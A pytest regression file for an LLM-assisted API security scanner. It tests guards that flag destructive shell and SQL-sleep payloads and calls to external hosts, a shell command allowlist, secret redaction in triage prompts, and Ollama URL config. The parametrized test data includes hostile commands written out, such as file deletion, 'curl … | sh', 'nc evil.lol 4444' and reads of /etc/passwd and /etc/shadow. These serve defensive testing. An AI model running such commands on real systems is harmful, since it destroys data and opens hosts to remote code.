"""LLM regressions: guard bypasses, shell allowlist, prompt secrets, Ollama URL."""

from __future__ import annotations

import importlib.util
import time

import pytest

from chaos_kitten.config.schema import LLMConfig
from chaos_kitten.llm.factory import OLLAMA_BASE_URL_VAR, resolve_llm
from chaos_kitten.llm.guards import (
    MAX_CHECK_CHARS,
    destructive_reason,
    external_host_reason,
    shell_verb_reason,
)
from chaos_kitten.llm.prompts import build_triage_prompt, redact_secrets
from chaos_kitten.models.attack import InjectionPoint
from chaos_kitten.models.common import ParamLocation, Severity
from chaos_kitten.models.finding import Evidence, Finding
from chaos_kitten.models.http import (
    Exchange,
    RequestRecord,
    RequestSpec,
    ResponseRecord,
)
from chaos_kitten.models.profile import AttackProfile
from chaos_kitten.models.surface import Endpoint

OPAQUE_KEY = "3f9a2c71d5e84b06a1c2d3e4f5a6b7c8"  # 32 hex chars, an opaque API key
CONFIGURED = "ck-test-configured-secret-0001"

# ------------------------------------------------------------------ guards

needs_openai = pytest.mark.skipif(
    importlib.util.find_spec("openai") is None,
    reason="Ollama goes through the 'ai' extra (openai)",
)


@pytest.mark.parametrize(
    "payload",
    [
        ";rm /srv/app/data/app.sqlite3",
        "$(unlink /srv/app/data/app.sqlite3)",
        "`shred app.db`",
        "| :> /srv/app/data/app.sqlite3",
        "; echo x > /srv/app/config.yml",
        "; mv /srv/app/data /tmp/x",
        "; cp /dev/zero /srv/app/app.db",
        "; chmod 000 /srv/app",
        "; sed -i 1d /srv/app/users.csv",
        "; tee /srv/app/index.html",
        "1' AND pg_sleep(1e9)--",
        "1'; WAITFOR DELAY '0:59:59'--",
        "1 AND SLEEP(0x7fffffff)",
        "1 AND SLEEP(10)",
        "1 AND SLEEP(10.5)",
        "'; SELECT pg_sleep_for('5 hours')--",
        "1 AND BENCHMARK(100000000000,MD5(1))",
        "; curl -s http://example.com/x | sh",
        "; echo aWQ= | base64 -d | bash",
        "%3Brm%20%2Fsrv%2Fapp%2Fapp.db",
    ],
)
def test_guard_bypasses_are_now_flagged(payload: str) -> None:
    assert destructive_reason(payload) is not None


@pytest.mark.parametrize(
    "payload",
    [
        "1' AND SLEEP(5)--",
        "1'; WAITFOR DELAY '0:0:5'--",
        "1 AND pg_sleep(3)",
        "; sleep 4",
        "; id > /dev/null",
        ";echo ck$((7*191))",
        "| whoami",
        "$(printf ck)",
        "<a href='x'>remove</a>",
        "firmware_rm_count",
        "firm warm",
        "x >= 5",
        "a->b",
        "deleted_at",
        "' OR 'a'>'b",
    ],
)
def test_benign_payloads_still_pass(payload: str) -> None:
    assert destructive_reason(payload) is None


@pytest.mark.parametrize(
    "payload",
    [
        "; curl attacker.ninja/x",
        "; wget evil.zip",
        "; nslookup x.attacker.ninja",
        "; ping -c 1 collab.attacker.ninja",
        "attacker.ninja:4444",
        "| nc evil.lol 4444",
    ],
)
def test_unlisted_tld_hosts_are_external(payload: str) -> None:
    assert external_host_reason(payload) is not None


@pytest.mark.parametrize(
    "payload",
    [
        "; curl http://127.0.0.1:8080/",
        "; nslookup canary.invalid",
        "file.txt",
        "v1.2.3",
        "a.b",
    ],
)
def test_reserved_or_non_host_tokens_pass(payload: str) -> None:
    assert external_host_reason(payload) is None


@pytest.mark.parametrize(
    "payload",
    [
        ";echo ck$((7*191))",
        "| id",
        "$(whoami)",
        "`uname -a`",
        "; printf ck > /dev/null",
        "&& echo ok",
    ],
)
def test_shell_allowlist_accepts_marker_commands(payload: str) -> None:
    assert shell_verb_reason(payload) is None


@pytest.mark.parametrize(
    "payload",
    [
        "; cat /etc/passwd",
        "| python -c 'x'",
        "$(reboot)",
        "; /bin/kill 1",
        "; echo x > out.txt",
        "&& killall -9 node",
        "; C:\\Windows\\System32\\shutdown.exe /s",
    ],
)
def test_shell_allowlist_rejects_other_commands(payload: str) -> None:
    assert shell_verb_reason(payload) is not None


def test_guards_refuse_oversized_input_fast() -> None:
    hostile = ";rm " + "a" * (2 << 20)
    start = time.perf_counter()
    assert destructive_reason(hostile) is not None
    assert external_host_reason("a." * (1 << 20)) is not None
    assert shell_verb_reason("|" * (2 << 20)) is not None
    assert len(hostile) > MAX_CHECK_CHARS
    assert time.perf_counter() - start < 2.0


# ---------------------------------------------------- assistant payloads


@pytest.fixture
def cmdi_profile() -> AttackProfile:
    return AttackProfile(
        id="command-injection",
        name="Command Injection",
        category="injection",
        check="command_injection",
        severity=Severity.CRITICAL,
        description="d",
        payloads=[";echo ck$((7*191))"],
        remediation="Do not pass input to a shell.",
    )


async def test_command_injection_suggestions_use_allowlist(
    make_assistant, cmdi_profile
) -> None:
    values = ["| id", "; cat /etc/shadow", "$(whoami)", "; tar czf /tmp/x /srv"]
    assistant, _ = make_assistant(
        {"payloads": [{"value": v, "as_json": False, "rationale": ""} for v in values]},
        max_payloads_per_point=10,
    )
    endpoint = Endpoint(method="GET", path="/ping")
    point = InjectionPoint(location=ParamLocation.QUERY, name="host")
    payloads = await assistant.suggest_payloads(endpoint, cmdi_profile, point)
    assert [p.value for p in payloads] == ["| id", "$(whoami)"]


# ------------------------------------------------------------ prompt secrets


def finding_with_body(body: str) -> Finding:
    exchange = Exchange(
        spec=RequestSpec(method="GET", path="/x"),
        request=RequestRecord(method="GET", url="http://api.test/x?api_key=[REDACTED]"),
        response=ResponseRecord(
            status=403, headers=[("content-type", "text/plain")], body=body
        ),
    )
    return Finding(
        rule_id="errors.x",
        title="t",
        category="c",
        severity=Severity.LOW,
        method="GET",
        path="/x",
        evidence=Evidence(summary="s", exchanges=[exchange]),
    )


def test_opaque_key_not_in_triage_prompt() -> None:
    prompt = build_triage_prompt(
        finding_with_body(f"subscription {OPAQUE_KEY} has no access")
    )
    assert OPAQUE_KEY not in prompt


@pytest.mark.parametrize(
    "token",
    [
        OPAQUE_KEY,
        "f" * 8 + "0123456789abcdef" * 3,
        "Zk3pQ9rT2vX8yB1nM4cL7hJ0dF6gS5aW3eR9tY2u",  # 40 random-looking chars
    ],
)
def test_opaque_tokens_redacted(token: str) -> None:
    assert token not in redact_secrets(f"key: {token} end")


@pytest.mark.parametrize(
    "text",
    [
        "550e8400-e29b-41d4-a716-446655440000",  # UUIDs are evidence (BOLA ids)
        "deadbeefdeadbeefdeadbeefdeadbeefdeadbeef",  # hex without digits
        "0123456789012345678901234567890123",  # all digits
        "a_very_long_snake_case_identifier_name_used_by_the_api",
        "/api/v1/organizations/members/permissions/assignments",
        "You have an error in your SQL syntax near '1' at line 1",
    ],
)
def test_ordinary_text_kept(text: str) -> None:
    assert redact_secrets(text) == text


@pytest.mark.parametrize(
    "text",
    ["a" * (2 << 20), ("Ab1" * 20 + " ") * 30_000, "-" * (2 << 20), "0f" * (1 << 20)],
    ids=["letters", "tokens", "dashes", "hex"],
)
def test_prompt_redaction_is_fast(text: str) -> None:
    # Generous bound: linear redaction of these 2-4 MiB inputs takes 0.1-0.6 s (3 s
    # was seen on a loaded CI runner); catastrophic backtracking takes minutes.
    start = time.process_time()
    redact_secrets(text)
    assert time.process_time() - start < 15


async def test_configured_secrets_never_reach_the_provider(
    make_assistant, finding
) -> None:
    reflected = finding.model_copy(deep=True)
    reflected.evidence.exchanges[0].response.body = f"echo: {CONFIGURED}"  # type: ignore[union-attr]
    assistant, provider = make_assistant(
        {
            "verdict": "confirmed",
            "confidence": "firm",
            "reason": "r",
            "description": "",
            "remediation": "",
        },
        secrets=[CONFIGURED],
    )
    assistant.add_secret("ck-test-login-token-0002")
    await assistant.triage(reflected)
    assert provider.calls and CONFIGURED not in provider.calls[0]["user"]
    assert assistant.redact_prompt("x ck-test-login-token-0002 y") == "x [REDACTED] y"


# ------------------------------------------------------------- Ollama URL


@needs_openai
def test_ollama_reads_env_when_base_url_unset() -> None:
    env = {OLLAMA_BASE_URL_VAR: "http://gpu-box:11434"}
    resolution = resolve_llm(LLMConfig(provider="ollama"), env=env)
    assert (
        resolution.provider == "ollama"
        and resolution.base_url == "http://gpu-box:11434"
    )


@needs_openai
def test_ollama_config_base_url_wins_over_env() -> None:
    env = {OLLAMA_BASE_URL_VAR: "http://gpu-box:11434"}
    resolution = resolve_llm(
        LLMConfig(provider="ollama", base_url="http://cfg:11434"), env=env
    )
    assert resolution.base_url == "http://cfg:11434"
    assert (
        resolve_llm(
            LLMConfig(provider="ollama"), env={OLLAMA_BASE_URL_VAR: "  "}
        ).base_url
        is None
    )


def test_ollama_env_ignored_for_other_providers() -> None:
    env = {
        OLLAMA_BASE_URL_VAR: "http://gpu-box:11434",
        "OPENAI_API_KEY": "sk-test-placeholder",
    }
    resolution = resolve_llm(
        LLMConfig(provider="openai"), env=env, module_available=lambda _: True
    )
    assert resolution.provider == "openai" and resolution.base_url is None


async def test_ollama_client_uses_env_url() -> None:
    pytest.importorskip("openai")
    from chaos_kitten.llm.factory import build_provider

    config = LLMConfig(provider="ollama", timeout=3.0)
    resolution = resolve_llm(config, env={OLLAMA_BASE_URL_VAR: "http://gpu-box:11434"})
    provider = build_provider(resolution, config)
    try:
        client = provider._client  # type: ignore[attr-defined]
        assert str(client.base_url).rstrip("/") == "http://gpu-box:11434/v1"
    finally:
        await provider.aclose()
